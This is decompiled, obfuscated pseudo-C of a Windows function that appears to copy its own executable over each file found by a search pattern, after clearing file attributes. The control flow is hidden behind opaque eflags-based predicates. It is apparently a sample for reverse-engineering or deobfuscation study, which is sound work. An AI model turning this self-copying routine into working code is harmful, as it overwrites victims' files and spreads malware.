extern char g_6c2140;
extern char g_70753f;
extern char g_72da25;
extern char g_738cb5;

int VM_1()
{
    int tmp_697;  // tmp #697
    int tmp_709;  // tmp #709
    unsigned int *v0;  // [bp-0x398]
    int tmp_157;  // tmp #157
    unsigned int *v1;  // [bp-0x394], Other Possible Types: unsigned int
    unsigned int v2;  // [bp-0x390]
    unsigned int *v3;  // [bp-0x38c]
    unsigned int v4;  // [bp-0x384]
    unsigned int v5;  // [bp-0x380]
    unsigned int v6;  // [bp-0x370]
    unsigned int v7;  // [bp-0x368]
    unsigned int v8;  // [bp-0x364]
    char v9;  // [bp-0x360]
    char v10;  // [bp-0x35c]
    char v11;  // [bp-0x330]
    char v12;  // [bp-0x10c]
    unsigned int v13;  // [bp-0x8]
    unsigned int *v15;  // eax
    unsigned int *v16;  // esi
    unsigned int v17;  // d
    unsigned int v18;  // id
    unsigned int v19;  // ac
    unsigned int v20;  // d
    unsigned int v21;  // id
    unsigned int v22;  // ac
    unsigned int v23;  // eax
    unsigned int v27;  // eax

    v13 = 3141592654 ^ &v9;
    GetModuleFileNameW(NULL, &v12, 0x100);
    v15 = FindFirstFileW(&g_6c2140, &v10);
    v1 = v15;
    if ((!((*((int *)(0x2c0000 + (-1 + ((64 & ~(-2070 & ([D] x86g_calculate_eflags_all(0xf<32>, (BitwiseNeg ((BitwiseNeg Load(addr=stack_base-916, size=4, endness=Iend_LE)) - 0x1<32>)), 0x0<32>, 0x0<32>) | 514 | 0x200000) | 2069 & ([D] x86g_calculate_eflags_all(0x3<32>, (BitwiseNeg Load(addr=stack_base-916, size=4, endness=Iend_LE)), 0xffffffff<32>, 0x0<32>) | 514 | 0x200000))) >> 6) & 4696628 | ~(-1 + ((64 & ~(-2070 & ([D] x86g_calculate_eflags_all(0xf<32>, (BitwiseNeg ((BitwiseNeg Load(addr=stack_base-916, size=4, endness=Iend_LE)) - 0x1<32>)), 0x0<32>, 0x0<32>) | 514 | 0x200000) | 2069 & ([D] x86g_calculate_eflags_all(0x3<32>, (BitwiseNeg Load(addr=stack_base-916, size=4, endness=Iend_LE)), 0xffffffff<32>, 0x0<32>) | 514 | 0x200000))) >> 6)) & 4696774))) ^ (-1 + ((64 & ~(-2070 & ([D] x86g_calculate_eflags_all(0xf<32>, (BitwiseNeg ((BitwiseNeg Load(addr=stack_base-916, size=4, endness=Iend_LE)) - 0x1<32>)), 0x0<32>, 0x0<32>) | 2097666) | 2069 & ([D] x86g_calculate_eflags_all(0x3<32>, (BitwiseNeg Load(addr=stack_base-916, size=4, endness=Iend_LE)), 0xffffffff<32>, 0x0<32>) | 2097666))) >> 6) & 4696628 | ~(-1 + ((64 & ~(-2070 & ([D] x86g_calculate_eflags_all(0xf<32>, (BitwiseNeg ((BitwiseNeg Load(addr=stack_base-916, size=4, endness=Iend_LE)) - 0x1<32>)), 0x0<32>, 0x0<32>) | 2097666) | 2069 & ([D] x86g_calculate_eflags_all(0x3<32>, (BitwiseNeg Load(addr=stack_base-916, size=4, endness=Iend_LE)), 0xffffffff<32>, 0x0<32>) | 2097666))) >> 6)) & 4696774)) - 1) ^ 0x49900f00) + 742632886 == 7572661)
    {
        v8 = ~(&v9);
        v7 = ~(v13);
        v8 = ~(v7) & ~(v8);
        v7 = ~(v13) & ~(&v9);
        v8 = ~(v7) & ~(v8);
        tmp_697 = v8;
        v6 = tmp_697;
        security_check_cookie(v6);
        return 1;
    }
    SetFileAttributesW(&v11, 128);
    v2 = [D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | 0x200000;
    while (true)
    {
        tmp_709 = v1;
        v1 = v2;
        v0 = tmp_709;
        v16 = v0;
        v17 = (v1 >> 10 == 1 ? -1 : 1);
        v18 = (v1 >> 21 == 1 ? 1 : 0);
        v19 = (v1 >> 18 == 1 ? 1 : 0);
        CopyFileW(&v12, &v11, 0);
        tmp_157 = [D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v17 & 0x400 | v18 * 0x200000 & 0x200000 | v19 * 0x40000 & 0x40000;
        v20 = (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v17 & 0x400 | v18 << 21 & 0x200000 | v19 << 18 & 0x40000) >> 10 == 1 ? -1 : 1);
        v21 = (tmp_157 >> 21 == 1 ? 1 : 0);
        v22 = (tmp_157 >> 18 == 1 ? 1 : 0);
        v23 = FindNextFileW(v16, &v10);
        v5 = v23;
        v4 = [D] x86g_calculate_eflags_all(0xf<32>, Load(addr=stack_base-896, size=4, endness=Iend_LE), 0x0<32>, 0x0<32>) | 514 | v20 & 0x400 | v21 * 0x200000 & 0x200000 | v22 * 0x40000 & 0x40000;
        v3 = v16;
        if (7526949 + ~(__ROL__((*((int *)(0x2c0000 + (-1 + ((64 & ([D] x86g_calculate_eflags_all(0xf<32>, Load(addr=stack_base-896, size=4, endness=Iend_LE), 0x0<32>, 0x0<32>) | 514 | v20 & 0x400 | v21 << 21 & 0x200000 | v22 << 18 & 0x40000)) >> 6) & 4444593 | ~(-1 + ((64 & ([D] x86g_calculate_eflags_all(0xf<32>, Load(addr=stack_base-896, size=4, endness=Iend_LE), 0x0<32>, 0x0<32>) | 514 | v20 & 0x400 | v21 << 21 & 0x200000 | v22 << 18 & 0x40000)) >> 6)) & 4444739))) ^ (-1 + ((64 & ([D] x86g_calculate_eflags_all(0xf<32>, Load(addr=stack_base-896, size=4, endness=Iend_LE), 0x0<32>, 0x0<32>) | 514 | v20 & 0x400 | v21 << 21 & 0x200000 | v22 << 18 & 0x40000)) >> 6) & 4444593 | ~(-1 + ((64 & ([D] x86g_calculate_eflags_all(0xf<32>, Load(addr=stack_base-896, size=4, endness=Iend_LE), 0x0<32>, 0x0<32>) | 514 | v20 & 0x400 | v21 << 21 & 0x200000 | v22 << 18 & 0x40000)) >> 6)) & 4444739)) - 1, 3) + 1) == 7370047)
            break;
        v2 = v4;
        SetFileAttributesW(&v11, 128);
        v2 = [D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | (v2 >> 10 == 1 ? -1 : 1) & 0x400 | (v2 >> 21 == 1 ? 1 : 0) * 0x200000 & 0x200000 | (v2 >> 18 == 1 ? 1 : 0) * 0x40000 & 0x40000;
        v1 = v3;
    }
    v27 = security_check_cookie(3141592654);
    return v27;
}
